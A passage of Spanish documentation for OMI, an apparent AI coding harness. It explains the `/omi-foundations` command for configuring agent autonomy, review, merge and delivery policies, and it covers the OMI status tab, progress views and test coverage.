La Review observada vive en la sesión que la ingirió. Restaurar, recargar o reabrir la sesión no la recrea: la cadena no encadena Land con una Review que no vio. El próximo paso sale de los hallazgos ya registrados y no gasta otro intento ni otro dispatch: sin pendientes, `/omi-work land`, que relee GitHub y exige la Review confirmada del HEAD; con pendientes, `/omi-work fix`; con uno que necesita una persona, la pausa lo dice.

Un rechazo o un error del efecto lleva un código genérico y su texto como detalle. Si el pin fresco quita la continuidad a mitad de cadena, el motivo lo dice, en vez de «manual». El motivo deja de mostrarse si cambió el sujeto o empezó otra operación después de la pausa. Se borra al empezar una corrida nueva de la cadena, al correr un comando `/omi-work adopt | review | fix | land | ship` y al adoptar el PR. Deshabilitar la continuidad o cambiar sus modos sólo controla acciones futuras: no revierte pushes, merges ni entregas remotas ya observadas. Las capacidades desconectadas siguen desconectadas.

## Configurar el proceso: `/omi-foundations`

Un solo comando configura el proceso de desarrollo del repo de punta a punta (#115): **`/omi-foundations`**, **f** en la [pestaña OMI](#pestaña-omi) o «Foundations» en la paleta (Ctrl K). Ya no existen `/omi-setup`, `/omi-work foundations`, `/omi-work profiles`, `/omi-permitidos`, la tecla **s**, «Configurar lo que falta», «Perfiles del harness» ni `omi init --development`.

Son [preguntas en tanda](#preguntas-en-tanda), con las mismas teclas. Reglas de cada pantalla:

- El título dice dónde estás. Ejemplo: «Foundations · chichex/omi-code · 5/7 Land».
- El valor vigente va primero, marcado «(actual)», y Enter lo mantiene. Si no está entre las opciones (por ejemplo, una espera de 25 min), se agrega con su propio nombre.
- Cada opción dice la acción concreta: «Te pregunta antes de mergear», «Mergea sin preguntarte».
- **Esc** en cualquier pantalla sale sin escribir nada.

**Primera pregunta: el camino.** «¿Cómo querés configurar OMI en este repo?» → **Configurar en detalle** (recorrés los 7 bloques), **Todo automático**, **De punta a punta** o **Todo con tu sí**. El camino vigente va primero; si la configuración es mixta, va primero «en detalle». Los caminos rápidos van directo al resumen, sin más preguntas: `f` → `2` → `1` deja todo en automático. Desde ese resumen, «Configurar en detalle» recorre los bloques con esos valores como punto de partida. Sin KB (offline, sin login o sin producto) no hay camino: sólo se edita el bloque Modelos, que es de esta máquina.

| | Todo automático | De punta a punta | Todo con tu sí |
|---|---|---|---|
| Las 7 etapas | Automático | Automático | Con tu sí |
| Dudas | Decidir solo y anotarlo en el PR | Preguntar hasta aprobar la receta, decidir después | Preguntarte |
| Al rendirse | Seguir y anotarlo en el PR | Seguir, salvo un blocker de security | Frenar y preguntarte |
| Acción incierta que no se puede leer | Asumir que falló y repetir | Asumir que falló y repetir | Frenar |
| Comandos | No preguntar ninguno | No preguntar ninguno | Conservar las reglas |
| Land · qué puede mergear | Riesgo alto aunque haya avisos de seguridad | Riesgo alto aunque haya avisos de seguridad | — |
| Ship · si falla | Fix-forward, si hay Ship configurado | Fix-forward, si hay Ship configurado | — |

Ninguno toca quién revisa, los intentos, el método, los checks, el destino de Ship ni los modelos. Sin Intentos configurado, «Asumir que falló y repetir» repite una operación tantas veces como el «después» del bloque Intentos (las rondas post-PR, 2 por defecto). Con «Frenar» no repite ninguna, como siempre. Ejemplo: en un repo que nunca configuró Intentos, `f` → `2` → `1` muestra «Intentos: 3 antes / 2 después · sin reintentos de operaciones → 3 antes / 2 después».

«Anotarlo en el PR»: antes de publicarlo, la decisión va en «Decisiones que tomó OMI» del cuerpo; después, en un comentario. Su primera línea es el marcador `<!-- omi-development:autonomy id=autonomy:N -->`: antes de comentar, OMI lo busca entre los comentarios de su cuenta y no lo repite. Dice qué pasó, la regla aplicada y el próximo paso, y lista un ítem por hallazgo (nombre corto, severidad y una línea cortada en un espacio) o por pregunta de `omi_ask` (con su recomendada). Si no entran todos, el último dice cuántos faltan. Ejemplo:

```md
**OMI decidió sola** · Intentos agotados

- **Qué pasó:** se agotaron las rondas de corrección.
- **Regla aplicada:** «Al rendirse: seguir», de Foundations
- **Próximo paso:** pasar a Land con los hallazgos que quedan anotados
- **Quedan 10 hallazgos anotados en el PR, para después del merge:**
  - land-confirm-check-states · alta · En la confirmación de Land, cualquier estado de check distinto de…
  - y 2 más
```

#### Dudas por etapa

«¿Qué hace OMI cuando tiene una duda?» tiene tres respuestas. Se guardan en `reglas.dudas` del bloque de Foundations (versión 2, sin cambios de formato):

| Valor | Antes de aprobar la receta | Con la receta aprobada (también después del PR) |
|---|---|---|
| Preguntarte (`preguntar`) | Pregunta | Pregunta |
| Preguntar hasta aprobar la receta, decidir después (`decidir_tras_receta`) | Pregunta | Decide sola y lo anota en el PR |
| Decidir solo y anotarlo en el PR (`decidir`) | Decide sola | Decide sola |

Qué cae de cada lado con `decidir_tras_receta`:

- **Pregunta:** el pedido ambiguo del arranque, el `needs-info` de Explorar y las inferencias bajo el umbral. Ejemplo: «¿El valor esperado es 2?» con confianza 60 espera tu respuesta.
- **Según la receta:** un acuerdo de alcance sin cita y un `pause` del agente. Antes de aprobar la receta te preguntan; después, OMI decide.
- **Decide:** `omi_ask` con la receta aprobada, un hallazgo de la Review que pide una persona y una corrección que el evaluador no da por segura.

Cuando decide, `omi_ask` y `pause` se rechazan con el motivo («No se preguntó…», «No se pausó…»), la duda queda anotada para el PR con el freno «El agente quería pausar» y el agente sigue con la opción recomendada. La guía del agente deja de ofrecerle `omi_ask` en esas etapas.

Un OMI anterior a este valor lee el bloque como inválido y, en una máquina que todavía no lo aceptó, sigue con su última revisión aceptada: actualizá todas las máquinas antes de guardarlo.

Ojo al bajar de versión: en una máquina que ya aceptó `decidir_tras_receta`, un OMI anterior a este valor no sigue con la revisión de antes. El registro local guarda sólo la última aceptada y esa versión no la puede leer: rige el default (nada pregunta) hasta que aceptes Foundations de nuevo, con un valor de Dudas que esa versión entienda.

**Los 7 bloques en detalle.** Cada uno arranca con una puerta, «Land · hoy: sólo riesgo bajo · squash · sin checks extra · base main» → **Mantener** · **Cambiar**. Si no cambiás nada, son 7 Enter y sale con «Sin cambios», sin pedir Guardar.

1. **Autonomía.** «¿Cómo avanza …?» por etapa, en dos pantallas con pestañas (Arranque, Receta, Push y PR draft, Review, Corrección, Land y Ship) → Automático · Con tu sí · Manual (sólo después del PR: «Se detiene; seguís con `/omi-work land`»). Una elección cubre la continuidad y el modo de la etapa; una etapa mixta ofrece «Mantener como está». Después, «¿Qué hace OMI cuando tiene una duda?» (Preguntarte · Preguntar hasta aprobar la receta, decidir después · Decidir solo y anotarlo en el PR; ver [Dudas por etapa](#dudas-por-etapa)), «¿Qué hace cuando se le acaban los intentos?» y «Si una acción queda incierta y GitHub no deja leer cómo terminó, ¿qué hace?».
2. **Comandos.** Las reglas de confirmación (ver [Qué escribe en la KB y cuándo](#qué-escribe-en-la-kb-y-cuándo)) y «¿Qué comandos ya no te preguntan en este repo?» → Conservar · Revisar, que muestra la lista y deja marcar los que se quitan.
3. **Review.** «¿Quién revisa el PR?» → Revisor local · GitHub Actions · `<workflow>` · Personas en GitHub («¿Quiénes tienen que aprobar?», con los logins), y cuánto espera (20, 10, 40 o 60 min). Con GitHub Actions, el modelo (Default del workflow · Opus 5.5 · Sonnet 5.5 · Fable 5.1) y el esfuerzo (Default del workflow · high · xhigh · max), sólo con los valores que el `workflow_dispatch` declara: fijar un input que no acepta haría fallar el dispatch.
4. **Intentos.** «¿Cuántas veces intenta OMI arreglar algo antes de rendirse?» → 2 · 3 · 5 · 10. Un número para los rojos antes del PR, las rondas de la Review y los reintentos; el presupuesto sale de ahí. Si hoy difieren, la vigente es «3 antes / 2 después (actual)». Si los reintentos de operaciones no son el «después», también se dice: «3 antes / 2 después · sin reintentos de operaciones (actual)».
5. **Land.** Qué puede mergear (Sólo riesgo bajo · Riesgo alto · Riesgo alto aunque haya avisos de seguridad), cómo mergea (sólo los métodos que permite la rama, leídos de GitHub con GETs) y qué checks extra tienen que estar en verde (los vistos en el último PR mergeado, en multiselección). La base sale de `origin/HEAD`: se muestra, no se pregunta.
6. **Ship.** «¿Cómo se entrega después del merge?» → Configurar destino · Manual (la declarás vos) · Este repo no necesita Ship. El destino se propone con lo detectado (GitHub Actions · `<workflow>`, OMI · `<servicio>` · stage o prod) o se escribe; después, si OMI dispara la entrega o la observa (sólo GitHub Actions), cómo comprueba que funcionó (recibo del proveedor o un health check, por ejemplo `/health`), qué hace si falla (Frenar · Rollback, con el workflow que lo hace · Fix-forward) y cuánto espera (30, 15 o 60 min).
7. **Modelos**, de esta máquina: una sola pregunta, el [perfil por defecto](#perfiles-de-modelos). Los perfiles se crean y editan en la tabla de Perfiles.

**Resumen.** Muestra sólo lo que cambió, viejo → nuevo, y lo que Guardar hace aunque ninguna perilla cambie (aceptar una revisión de la KB, crear un bloque que falta). Ejemplo:

```text
Esto cambia:
Land · riesgo: Sólo riesgo bajo → Riesgo alto aunque haya avisos de seguridad
Comandos · ya no preguntan: quitar «git log *»
Modelos · por defecto: ningún perfil → Rápido
› 1. Guardar · 2. Volver a un bloque · 3. No guardar
```

Desde un camino rápido, la segunda opción es «Configurar en detalle». **Volver a un bloque** abre sus preguntas y vuelve al resumen.

**Un solo Guardar escribe todo**: el bloque `omi-foundations` y el `omi-development-lifecycle` en un único documento de perillas (lo ajeno conserva sus bytes), las dos aceptaciones locales y lo local (los permitidos que quitaste y el perfil por defecto). Si las perillas no cambian, no escribe la KB. Garantías:

- Abrir no acepta ni escribe nada. Configurar no ejecuta workflows, merges ni deploys.
- Antes de guardar relee la identidad de origin, KB, producto y repo. Si cualquiera de los dos bloques cambió en la KB mientras editabas, no guarda nada: «La configuración cambió en la KB mientras la editabas; no se guardó nada.»
- El guardado de Foundations reemplaza el pin de la sesión (`supersede`/`replace`) y verifica lo escrito; el lifecycle se acepta sólo si la KB tiene exactamente el bloque guardado. Si falla después de escribir, el error dice en qué quedó.
- Guardar sin configurar Ship o sin tomar una recomendación posterga esa revisión del lifecycle: no se vuelve a ofrecer sola.
- Sin `origin/HEAD` y sin lifecycle en la KB, edita lo que no depende de la base (Autonomía antes del PR, Comandos, Intentos y Modelos) y avisa: «Corré git remote set-head origin --auto y volvé a /omi-foundations.»

### Ofertas automáticas

OMI detecta solo lo que falta configurar y lo ofrece en una sola pregunta, «Falta configurar Foundations y el lifecycle. ¿Lo configurás ahora?» → **Configurar ahora**, que abre `/omi-foundations`, o **Más adelante**.

| Área | Se ofrece si | No se ofrece |
|---|---|---|
| Foundations | No hay ninguna v2 aceptada, ni en la KB ni la última local: ausente, bloque inválido, o registro/bloque del formato anterior | Hay una v2 vigente; la KB está caída u offline («no disponible»); el repo no tiene producto en la KB («no aplica») |
| Lifecycle | Sin configurar, aceptado sin Ship, revisión pendiente de aceptar, sin continuidad o con una Review GHA disponible | Aceptado sin recomendaciones; inválido (pide revisión humana); KB no disponible; sin `origin/HEAD` para crearlo |
| Proyecto OMI | Nunca: `omi init` vincula el repo y crea recursos en OMI. Sólo se informa | — |

Se dispara solo, sin apretar nada:

- **Al entrar al harness.**
- **Al abrir una sesión interactiva nueva** (arranque u `/new`, sin mensajes) en un repo de GitHub con la KB disponible. Espera la lectura de la KB en segundo plano y no interrumpe un turno que ya empezó. Si la charla empezó mientras leía, ya no es una sesión nueva y no abre nada. Un arranque con prompt (`omi "arreglá los 2 bugs"`) empieza con ese turno. Si la persona ya está escribiendo en el editor, la oferta no se abre, porque toma el foco y las teclas caerían en sus opciones. Sólo avisa: «Falta configurar Foundations y el lifecycle. No abrí la configuración porque estabas escribiendo. Cuando quieras: /omi-foundations.»
- **Al publicar el PR draft**, si el lifecycle falta, está pendiente o no tiene continuidad: sólo el lifecycle, nunca Foundations. Guardar no adopta el draft ya publicado: OMI avisa que para seguir con ese PR hay que usar `/omi-work adopt`. Una entrada `auto` o `ask` vale desde la próxima publicación. Si se publicó un stack, el aviso no manda a adopt: «Guardar no adoptó el stack. Este trabajo se publicó como stack de 2 PRs y el lifecycle no adopta stacks. Mergealos en orden con su sí.»

Nunca offline, sin UI (print o RPC), con la KB no disponible, ni al restaurar, recargar (`/reload`), retomar (resume) o bifurcar (fork) una sesión. Se ofrece una vez por revisión y sesión.

Al abrir una sesión nueva, cada área ofrecida deja una marca en `<OMI_HOME>/agent/setup-offers` justo antes de la pregunta. Así otra sesión u otro proceso no repite la oferta. Verla y cerrarla con Esc la consume. Si la pregunta no llegó a mostrarse, la marca se libera y la próxima sesión nueva la vuelve a ofrecer. Un error de disco al marcar falla cerrado: esa oferta automática se pierde sin aviso, y `/omi-foundations` sigue funcionando.

Corre una configuración a la vez. Si la persona lanza `/omi-foundations` mientras la oferta todavía lee la KB, manda el comando. Si una ya está abierta, `/omi-foundations` no abre otra: «Ya hay una configuración abierta. Terminala o cerrala con Esc, y volvé con /omi-foundations. No se cambió nada.»

**Más adelante** se guarda por revisión: Foundations en su registro local y el lifecycle en su aceptación. No se vuelve a ofrecer solo hasta que esa revisión cambie; `/omi-foundations` abre igual. Un bloque de Foundations inválido es otra revisión si cambia su texto; editar otra parte de las perillas no la cambia. **Esc** no posterga ni escribe nada.

Cada ítem del diagnóstico tiene un estado: `ok`, `falta`, `formato anterior`, `pendiente` (una revisión sin aceptar), `recomendado` (△, por ejemplo una Review por GitHub Actions disponible), `opcional` (·, el proyecto OMI sin vincular), `inválido`, `no disponible`, `postergado` o `no aplica`. Se ve en la pestaña OMI, en FALTA CONFIGURAR. El diagnóstico es puro (`src/harness/config-doctor.ts`): usa la lectura de Foundations que la sesión ya hizo. Los slugs de `.omi/project.json` y los motivos de la KB son datos externos: sus controles e invisibles se muestran como `\uXXXX`, nunca como secuencias del terminal. Un lifecycle aceptado con Ship sin configurar no es «sin lifecycle»: Review y Land corren, y el ítem dice «Lifecycle aceptado sin Ship: Review y Land corren, pero la entrega no se verifica».

En la TUI, lo que falta se resuelve con `/omi-foundations`. Lo dicen publicar sin lifecycle, `/omi-work adopt` con la configuración ausente o pendiente, `/omi-work ship` sin Ship, la línea de Ship de `/omi-work status` y las pausas de la continuidad `config-required` y `ship-unconfigured`. La pausa `ship-manual` no manda a configurar: con Ship manual, la entrega se declara con `/omi-work ship`. Con la KB caída, el texto manda a `/mcp` o la red; con un bloque inválido, a revisar la KB. Por ejemplo:

```text
Lifecycle sin configurar para acme/app: configuralo con /omi-foundations. No se inició ningún efecto.
Lifecycle con cambios sin aceptar para acme/app: aceptalo con /omi-foundations. No se inició ningún efecto.
Continuidad en pausa · Ship no está configurado: configuralo con /omi-foundations y después corré /omi-work ship
Continuidad en pausa · Ship es manual y OMI no verifica la entrega: declarala con /omi-work ship
```

El agente ve lo mismo en su contexto, mientras falte algo, también lo postergado: «Falta configurar en este repo: Sin lifecycle: el trabajo termina en el PR draft, sin Review, Land ni Ship. Lo configura la persona con /omi-foundations…». Sale del diagnóstico que ya tiene la pestaña OMI, sin leer la KB en el turno. El proyecto OMI sin vincular, la KB caída y un bloque inválido no aparecen.

### Qué detecta para proponer

Al abrir la sesión, un detector lee en segundo plano los workflows, scripts, manifiestos y el vínculo `.omi/project.json` del checkout. Sólo lee: no ejecuta scripts ni copia comandos, URLs o secretos. Lo usan los bloques Review y Ship para proponer.

El detector marca un workflow como Review `omi-review-v1` sólo si tiene todos los marcadores que exige el runtime: los inputs `expected_head_sha` y `correlation_id` bajo `on.workflow_dispatch.inputs` (un `workflow_dispatch` comentado o una clave con ese nombre en un step no cuentan), un `run-name` con `omi-review-v1 PR #`, `inputs.pr` e `inputs.correlation_id`, y el artefacto `omi-review-v1-${{ inputs.correlation_id }}-${{ github.run_id }}-${{ github.run_attempt }}` con `review.json`. En este repo lo cumple `claude-review.yml`. Es una propuesta: el runtime igual valida run, artefacto y SHA. Un workflow de Review nunca se propone como destino de Ship, y uno que exige `model` o `effort` sin `default` no se propone para Review.

Las **recomendaciones** motivan la oferta:

- `continuity` ausente: «Continuidad sin configurar: el trabajo para en el PR draft».
- Un workflow `omi-review-v1` detectado mientras la Review es local (o no hay config): propone pasarla a GitHub Actions.

Elegir GitHub Actions guarda la identidad del esquema:

```json
"provider": { "kind": "gha", "workflow": "claude-review.yml", "ref": "main", "contract": "omi-review-v1", "model": "claude-sonnet-5-5" }
```

`ref` es la base de Land, la rama de donde el runtime toma el workflow: tiene que estar en esa rama, no sólo en la del trabajo. `model` y `effort` son opcionales; omitirlos no cambia el hash de una config existente.

## Pestaña OMI

La pestaña **5 · OMI** (Ctrl 5 o `/omi-platform`) muestra toda la configuración a la vista, en vertical, sin apretar nada. Pedido del dueño (2026-11-23). Las secciones, en orden:

| Sección | Qué muestra |
|---|---|
| Proyecto OMI | El vínculo `.omi/project.json`, servicios y ambientes, como antes |
| Foundations | Origen y revisión; cada política en su línea con lo que hace en `ask` o `auto`; todos los patrones de confirmación, uno por línea; el aviso de la sesión y el motivo, por ejemplo el formato anterior o la KB caída |
| Lifecycle | Estado (`configurado`, `pendiente de aceptar`, `sin configurar`, `no disponible`, `inválido`, más `postergado`; aceptado sin Ship es `configurado · … · Ship sin configurar`); Review con quién revisa, el mismo texto que el resumen de `/omi-foundations` («Revisor local», «Personas en GitHub (ada, bob)» o «GitHub Actions · `workflow@ref` · modelo: Opus 5.5 · esfuerzo: xhigh») y espera; correcciones con modo y rondas; Land con modo, base, método, riesgo máximo y checks requeridos; Ship con estado y cada destino campo por campo: proveedor, modo, qué hace si falla y con qué modo (`si falla: rollback (auto)`), espera, reintentos, workflow de rollback y lo que verifica (release con tag, assets y checksums, recibo, OMI, health y versión); presupuesto |
| Continuidad | Las cinco palancas con lo que hace cada modo, o «Deshabilitada: el trabajo para en el PR draft» |
| Falta configurar | El [diagnóstico](#configurar-el-proceso-omi-foundations), cada ítem con cómo resolverlo, o «Todo configurado» |

Teclas: **r** actualiza el proyecto OMI y relee la configuración de la KB; **f** abre [`/omi-foundations`](#configurar-el-proceso-omi-foundations); **p** o **P** abre la subvista **Perfiles de modelos**; **Esc** vuelve al chat. Las flechas, PgUp/PgDn, Home y la rueda desplazan la vista.

**Perfiles de modelos** es una subvista de OMI, no una séptima pestaña: conserva Ctrl 1–6. Muestra la misma grilla que la [tabla de perfiles](#perfiles-de-modelos) en sólo lectura, el perfil de esta sesión (el elegido acá o el predeterminado), el predeterminado de esta máquina y la captura fijada del trabajo activo (o si es legado). Los trabajos ya iniciados no cambian. **Enter** abre la tabla para editar y sólo **Ctrl S** escribe; **r** relee; **Esc** vuelve a OMI.

Un recorte a 80 columnas en `acme/app`, sin Foundations ni lifecycle (`…` marca lo omitido):

```text
 FOUNDATIONS · cuándo te pide confirmación el agente
 Origen: por defecto (sin configurar: nada pregunta)
 Se fija en esta sesión al empezar un trabajo.
 Arranque: auto. Crea el issue, el worktree y la sesión sin preguntar, con el
   texto del agente.
 …
 Patrones que requieren confirmación:
   (sin configurar: nada pregunta)
 Motivo: Sin Foundations para acme/app: rige el default, nada pregunta.

 LIFECYCLE · Review · Land · Ship
 Estado: sin configurar · el trabajo termina en el PR draft, sin Review, Land
   ni Ship

 CONTINUIDAD · cómo sigue después del PR draft
 Deshabilitada: el trabajo para en el PR draft.

 FALTA CONFIGURAR · hace 4s
 ✗ Foundations · falta: Sin Foundations para acme/app: rige el default, nada
   pregunta.
   Con /omi-foundations configurás el proceso; sólo Guardar escribe.
 …
```

De dónde salen los datos:

- La pestaña vive en otra extensión: el harness calcula la configuración y la publica por `pi.events` (`omi:config`). La pestaña sólo la lee; dibujar no hace I/O.
- Al abrir la sesión usa la lectura de Foundations que la sesión ya hizo: no suma llamadas a la KB. **r** relee la KB. Después de guardar con `/omi-foundations` también se relee.
- Foundations muestra el pin de la sesión con «Vigente en esta sesión». Si todavía no se fijó, muestra lo que va a regir con «Se fija en esta sesión al empezar un trabajo»: la v2 de la KB, la última aceptada en esta máquina o el default. Si la KB ya tiene otra revisión, lo dice: vale desde la próxima sesión.
- Con la KB caída, el lifecycle muestra la última aceptación local, rotulada «sólo para observar, no inicia efectos».
- Sin datos lo dice con el motivo: sin sesión persistente, leyendo, o la lectura falló. Si falla una relectura, se ve la anterior con el error.
- Sólo con la TUI interactiva; offline, **r** no consulta la KB.

Las líneas largas se parten al ancho y conservan la sangría: nada se corta a 80 ni a 132 columnas.

## Progreso en la TUI

`PROGRESO · #N` muestra ruta, etapa, actividad, pasos, checks observados y bloqueos. Con el lifecycle habilitado, el recorrido suma Review del PR, Land, Ship y Entrega verificada, y una sección **Review · Land · Ship** con presupuesto (intentos, rondas, tiempo activo), Review, checks del SHA actual, hallazgos, merge, cada destino Ship y bloqueos; la lateral resume hallazgos, rondas e intentos en una línea. `/omi-work status` muestra lo mismo. Un trabajo que terminó en PR draft sin lifecycle sigue como **PR draft abierto** y avisa que no hubo Review, Land ni Ship. El detalle muestra también Foundations: revisión, origen, tres políticas y patrones de confirmación verticales. En Implementar, Verificar y Abrir PR draft dice además la vuelta, con la misma cuenta del reducer: «Etapa: Verificar · active · vuelta 2 de 3 · queda 1 retry · amends 2 de 2». Mientras espera el turno de checks, la actividad dice a quién espera. Los eventos de lectura, comandos, preguntas y lentes actualizan la actividad sin esperar el refresco de recursos. El detalle incluye preguntas, evidencia, lentes e intentos anteriores. No convierte una tool exitosa ni un workflow verde de Actions en aprobación del PR.

El recorrido usa el catálogo de fases del harness y sus decisiones reales de ruta, no una lista paralela del renderer. Incluye pendientes, fases condicionales (Diagnóstico/Spec antes de conocer la ruta), no aplicables y los finales alternativos PR draft abierto/cierre sin cambio. `>` identifica la actual; los símbolos y textos distinguen avance sin depender del color. Un rojo esperado no hace fallar Implementar; los checks fallidos o interrumpidos conservan su significado observado. Un aviso de lente marca Verificar como △ **Con avisos**, durante la etapa y después de cumplida; sólo un blocker de Seguridad sin aceptar la marca como fallida. La lateral muestra cuántos avisos hay y la pantalla 6 y `/omi-progress` los listan, uno por lente. La sección del issue trae **Avisos de los lentes** y el PR draft los lleva en **Advertencias**, con el estado de cada lente pedido y sus hallazgos.

**6 · Progreso**, por Ctrl 6, pestaña/clic, paleta o `/omi-workflow`, muestra el recorrido completo y separa **Previsto** de **Real**. Usa desplazamiento de la vista de sólo lectura (flechas, PgUp/PgDn, Home/End y rueda) y Esc vuelve a Chat. La lateral muestra las etapas cuando entran todas, nunca una lista parcial que oculte la actual; en panes bajos mantiene su resumen, bloqueos, contadores y los otros bloques, con acceso indicado a la pantalla 6, sin scroll lateral. `/omi-progress` conserva el detalle.

La receta sólo prevé el ejecutor de Implementar. El modo real se observa desde tools ejecutadas en la sesión principal y tareas efectivamente iniciadas, no desde consultas status/result/cancel ni lotes sólo en cola. Se admite combinación inline/subagente; los lentes de Verificar se rotulan como llamadas aisladas, sin inventar una llamada a la tool subagent. No se afirma exclusividad ni éxito de una tarea por conocer su modo. Los metadatos durables son booleanos acotados por fase/vuelta, sin tareas, prompts ni outputs privados. Los estados anteriores siguen legibles con modo «sin observar»; restaurar no vuelve a lanzar jobs. Refresh los invalida y los eventos tardíos no acreditan otro pedido/vuelta.

El panel sólo pertenece al cwd/worktree/rama correctos, se reinicia al cambiar de sesión/árbol y prioriza bloqueos en panes bajos. Reemplaza el bloque Issue activo mientras hay un trabajo y respeta su visibilidad en Personalizar lateral; conserva Sesión, recursos y las demás preferencias. Usa el mismo renderer, temas y modales del workspace, sin otra interfaz web.

## Verificación del cambio

> Desde #133, los PTY del arranque (`development-begin-runtime`) y de Issues (`workspace-triage-runtime`) prueban el apagado: se llaman `flow-phase0-runtime` y `workspace-phase0-runtime`.

El arranque tiene sus propios tests, con Git, worktrees y sesiones reales y con GitHub y modelo falsos: pedido nuevo sin preguntar por defecto y con un solo sí con `arranque: ask`, issue existente sin duplicar, decir que no, token de un solo uso, guardas sin efectos y recarga sin kickoff. Los tests de pty real recorren el panel de issue existente y los tres resultados del pedido nuevo: harness, chat y falta de información. El del panel: Enter en Issues, el sí, Esc en la clasificación y el harness arrancado en el worktree. El del agente: un pedido en el chat, la tool, un turno que termina sin seguir, clasificar antes de crear el issue y antes del sí, reutilizar ese resultado y arrancar el harness en el worktree sólo después de confirmar. Los otros dos resultados continúan en el chat original sin recursos, con las tools normales y sin permisos nuevos. Los lentes tienen tests con Git real: la evidencia que reciben, los avisos que no frenan el PR draft, el bloqueo por un fail de Seguridad y un diff de más de 200.000 caracteres revisado por partes sin truncar, y ninguna llamada por encima del presupuesto, con la evidencia resumida y explícita cuando no entra. Land tiene tests de Seguridad en riesgo alto: `unknown`, sin resultado, sin correr o de otro contenido sacan el auto-Land con el motivo primero, rechazan una decisión por política y aparecen en la primera línea de la confirmación del merge; un `pass` del contenido o el riesgo bajo no cambian nada. El reintento tiene tests con un modelo falso con guion: un transitorio y después un resultado da pass con el uso sumado; tres errores dan `unknown` sin resultado con la causa y sin el error crudo; cuota, autenticación, un `unknown` juzgado y el abort de la persona (durante la llamada o el backoff) no se reintentan; un cuelgue se corta por el plazo, aunque el proveedor ignore el abort; y el refuter no recibe lo que quedó sin resultado. Los tests del flujo cubren las tres rutas con Git y comandos reales en repos temporales, modelos/GitHub falsos, consentimientos, invalidación, evidencia, recuperación, concurrencia, cancelación y panel estrecho/claro/oscuro. El cuerpo del PR draft tiene cobertura de su formato, de un único `Closes` fuera de bloques con datos hostiles (cierres falsos, menciones, HTML, `</details>`, marcadores, controles), de los presupuestos con aviso, del cuerpo exacto que recibe `gh` y se muestra antes del sí, y del recibo pendiente de un cuerpo anterior con `ask` y con `auto`. La sección del issue tiene cobertura del pedido byte a byte, marcadores rotos, contraste que la ignora, escape de contenido hostil (sin links, imágenes, autolinks, HTML ni menciones activos) y escrituras no confirmadas. El stack tiene tests del reducer (agrupación, plan de ramas y bases, PRs abiertos, actualización sin cambiar la identidad), de la publicación contra un GitHub falso (orden, bases, `Refs`/`Closes`, recuperación sin duplicar y validaciones por PR), de la actualización con Git real contra un remoto bare local (merge del de abajo, squash a `main` sin conflicto, re-apuntar, segunda corrida sin cambios, conflicto, PR cerrado y rama reescrita) y un recorrido completo con dos PRs encadenados. Los acuerdos del chat, de citas aceptadas y rechazadas (modelo, tools, mensajes de OMI, inventadas y triviales). Las preguntas en tanda tienen tests del componente (lo que dibuja y cada tecla, también respuesta libre, elección múltiple, pestañas y cancelar), del contrato de `omi_ask` (esquema, sin UI, cancelar, opción frente a texto libre y el harness) y un PTY real que abre una tanda dentro del workspace, con resize y Esc. `/omi-foundations` tiene tests del recorrido con el componente real de preguntas (`development-process-flow`): el camino vigente primero, el camino rápido `f` → `2` → `1` sin otras preguntas, los 7 Enter que salen «Sin cambios», el título con la posición, «(actual)» en vez de «(Recomendada)», ninguna opción con la palabra «efecto», cada bloque con sus opciones (métodos que permite la rama, checks del último PR, modelo y esfuerzo que declara el workflow, destino de Ship con rollback), la paginación de más de nueve modelos, el resumen con sólo lo que cambió y Esc en cualquier pantalla. Su integración usa Git temporal y KB falsa (`development-process-save`, `development-foundations-setup`, `development-command-catalog`): un solo Guardar escribe los dos bloques y lo local y acepta las dos revisiones, abrir o cancelar no escribe nada, un cambio concurrente en la KB no se pisa, el reemplazo de un bloque inválido o del formato anterior, la edición de reglas sin ejecución ni grant, y que `/omi-setup`, `/omi-permitidos`, `/omi-work profiles`, `/omi-work foundations` y `omi init --development` ya no existen. Los tests de persistencia cubren retry concurrente, límite de documento, aceptación pendiente frente a pin nuevo y fallos parciales sin permisos falsos. Los de las ofertas verifican que al arrancar el harness o una sesión nueva se ofrece una vez lo que falta, que no se abre con texto en el editor, con un prompt de arranque ni en una charla que empezó durante la lectura, que **Más adelante** persiste por revisión y Esc no escribe, que el formato anterior se avisa como tal, que publicar sin continuidad lo ofrece sin adoptar el draft, que la oferta y `/omi-foundations` no abren dos configuraciones a la vez, y que no se ofrece en resume, reload, fork, offline, sin UI ni con la KB caída. El diagnóstico tiene tests de un lifecycle aceptado sin Ship, que no se confunde con uno ausente, y de controles de terminal en `.omi/project.json` y en los motivos de la KB, que llegan escapados. La integración de áreas tiene tests de los textos que mandan a `/omi-foundations` (publicar sin lifecycle, `/omi-work adopt` y `/omi-work status`) y de la guía al agente: la línea está mientras falta algo y se va al configurarlo. La [pestaña OMI](#pestaña-omi) tiene tests del presenter a 132, 80 y 40 columnas (cada sección, los estados del lifecycle, el formato anterior, sin datos y sin cortes) y del harness que la publica: al abrir la sesión, con **r**, después de `/omi-foundations`, sin UI y offline. Son de renderer, no una evaluación visual humana. Foundations tiene tests con un MCP falso por HTTP y el `createMcpExtension` real de Pi, que fallan si un bump de Pi cambia cómo se registran o ejecutan las tools MCP o cómo se reemplaza `builtin:mcp`; y cuentan los avisos de aceptación, reutilización de permisos, cambio de etiqueta, `resume`, `replan`, rechazo, KB caída y bloque inválido o ajeno. La aprobación tiene cobertura específica de documento íntegro, comandos largos/multilínea y caracteres de control, navegación/resize/temas, decisiones negativas y revalidación durante la revisión. Una prueba con Pi en PTY real recorre 80×24, resize a 132×40 y vuelta, temas claro/oscuro, navegación hasta el final del comando, cancelar y aprobar explícitamente con GitHub falso; no es una evaluación visual humana. Lo que agregó el incidente de #98 y #99 tiene sus propios tests. La severidad de Seguridad (`harness-lenses`, `development-lenses`, `development-review`): falla cerrada sin severidad, con una inválida o desalineada, parseo con claves de más, partes sin resultado, el refuter y que un aviso no frena `verified` ni Land. La convergencia (`harness-security-convergence`, `development-security-convergence`, con Git real): qué baja y qué no, sin comparación, una base parcial, todas las rutas del hallazgo, rutas cortas y lo aceptado que reaparece. Las salidas humanas (`harness-accept-risk`, `development-accept-risk`, `harness-extra-round`, `development-extra-round`, `lifecycle-land`, `lifecycle-corrections`): sólo desde la TUI, por contenido y texto exacto, lo que borra la aceptación, el tope de vueltas y que no reanudan. El amend de rojos (`harness-amend`, `development-flow` con Git real): rojo con amend en la misma vuelta, retry que apunta a amend, 126/127 e interrumpidos. La paridad de la guía con el reducer (`development-autonomy`, `development-rounds`, `development-policy`): la regla de gates y la cuenta de vueltas. Los precedentes (`harness-lens-precedents`): tope, recorte y 